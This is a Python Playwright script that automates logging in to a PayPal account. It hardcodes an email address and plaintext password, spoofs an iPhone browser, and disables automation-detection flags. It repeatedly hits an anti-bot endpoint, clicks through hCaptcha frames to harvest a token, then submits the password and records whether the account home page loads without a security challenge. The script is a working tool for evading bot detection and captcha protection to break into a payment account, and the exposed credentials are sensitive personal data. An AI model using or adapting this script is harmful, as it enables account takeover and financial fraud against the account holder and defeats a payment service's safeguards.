import json,re,time,sys,os
from playwright.sync_api import sync_playwright
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
SIGN='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
OUT='i33239/'
EMAIL='a2empowerment@gmail.com'
PW='YRGMXNSYEF5ZNJX8'
def lg(*a,**k): print(' '.join(str(x) for x in a),flush=True)
def wr(n,s):
    try: open(OUT+n,'w').write(s if isinstance(s,str) else str(s))
    except Exception: pass

JS_DD="""async()=>{const fd=new URLSearchParams();document.querySelectorAll('input[name]').forEach(i=>fd.append(i.name,i.value));const r=await fetch('/signin?adsddcaptcha=1',{method:'POST',body:fd,headers:{'Content-Type':'application/x-www-form-urlencoded'},credentials:'include'});const t=await r.text();return [r.status,t.length,t.includes('login_email')];}"""
JS_FIELDS="""()=>{const o={};document.querySelectorAll('input[name]').forEach(i=>o[i.name]=i.value);return o;}"""

def ensure_form(pg):
    for att in range(12):
        if 'login_email' in pg.content(): return True
        try:
            r=pg.evaluate(JS_DD)
            lg('DD',att,r[0],r[1],r[2])
            if r[2]: return True
        except Exception as e: lg('DDERR',str(e)[:60])
        time.sleep(4)
        try:
            pg.goto(SIGN+'&_r='+str(att),wait_until='domcontentloaded',timeout=60000)
        except Exception: pass
        time.sleep(2)
    return 'login_email' in pg.content()

def email_step(pg,email):
    r=[0,'']
    for att in range(10):
        if 'login_email' not in pg.content():
            try: pg.goto(SIGN+'&_e='+str(att),wait_until='domcontentloaded',timeout=60000)
            except Exception: pass
            time.sleep(2)
            try: pg.evaluate(JS_DD)
            except Exception: pass
            time.sleep(2)
        data=pg.evaluate(JS_FIELDS)
        r=pg.evaluate("""async(a)=>{const fd=new URLSearchParams();for(const k in a)fd.append(k,a[k]);const r=await fetch('/signin',{method:'POST',body:fd,credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'}});const t=await r.text();return [r.status,t];}""", {**data,'login_email':email})
        lg('EMAILATT',att,r[0],len(r[1]))
        if 'htmlResponse' in r[1]: return r[1]
        time.sleep(4)
    return r[1]

def run(pw):
    br=pw.chromium.launch(args=['--disable-blink-features=AutomationControlled'])
    ctx=br.new_context(user_agent=UA,viewport={'width':390,'height':844},locale='en-US',is_mobile=True,has_touch=True)
    pg=ctx.new_page()
    try:
        pg.goto(SIGN,wait_until='domcontentloaded',timeout=60000); time.sleep(2)
        if not ensure_form(pg): lg('NOFORM'); br.close(); return False
        html=email_step(pg,EMAIL)
        try: html=json.loads(html).get('htmlResponse',html)
        except Exception: pass
        wr('challenge.html',html)
        if 'captcha-type' not in html:
            lg('NOCAPTCHA',html[:120].replace('\n',' ')); wr('nostep.html',html); br.close(); return False
        pg.set_content(html,wait_until='domcontentloaded'); time.sleep(3)
        tok=''
        for i in range(40):
            for f in pg.frames:
                if 'hcaptcha' in (f.url or ''):
                    try:
                        for sel in ['#checkbox','[role=checkbox]','div.checkbox','label']:
                            el=f.query_selector(sel)
                            if el: el.click(timeout=2500); break
                    except Exception: pass
            try:
                tok=pg.evaluate("""()=>{const t=document.querySelector('textarea[name=g-recaptcha-response]')||document.querySelector('textarea[name=h-captcha-response]');return t?t.value:'';}""")
            except Exception: tok=''
            if len(tok)>50: break
            time.sleep(3)
        lg('TOK',len(tok)); wr('token.txt',tok)
        if not tok: br.close(); return False
        res=pg.evaluate("""async(t)=>{const fd=new URLSearchParams();document.querySelectorAll('input[name]').forEach(i=>fd.append(i.name,i.value));fd.set('authchallenge_response',t);const r=await fetch('/auth/validatecaptcha',{method:'POST',body:fd,credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'}});return [r.status,(await r.text()).slice(0,300)];}""", tok)
        lg('VALID',res[0],res[1][:160].replace('\n',' '))
        base=pg.evaluate(JS_FIELDS)
        r4=pg.evaluate("""async(a,p)=>{const fd=new URLSearchParams();for(const k in a)fd.append(k,a[k]);fd.set('login_password',p);fd.set('login_email','%s');const r=await fetch('/signin',{method:'POST',body:fd,credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'}});return [r.status,(await r.text()).slice(0,300)];}"""%EMAIL, base, PW)
        lg('PWD',r4[0],r4[1][:180].replace('\n',' '))
        pg.goto('https://www.paypal.com/myaccount/home',wait_until='domcontentloaded',timeout=60000); time.sleep(3)
        b=pg.content(); lg('MYACC',len(b),'Security Challenge' in b,'log out' in b.lower())
        wr('myacc.html',b)
        ok='Security Challenge' not in b
        if ok:
            wr('LOGGEDIN.txt',EMAIL); pg.screenshot(path=OUT+'loggedin.png'); lg('#### LOGGED IN')
        br.close(); return ok
    except Exception as e:
        lg('ERR',str(e)[:200]); 
        try: br.close()
        except Exception: pass
        return False

with sync_playwright() as pw:
    run(pw)
lg('DONE')
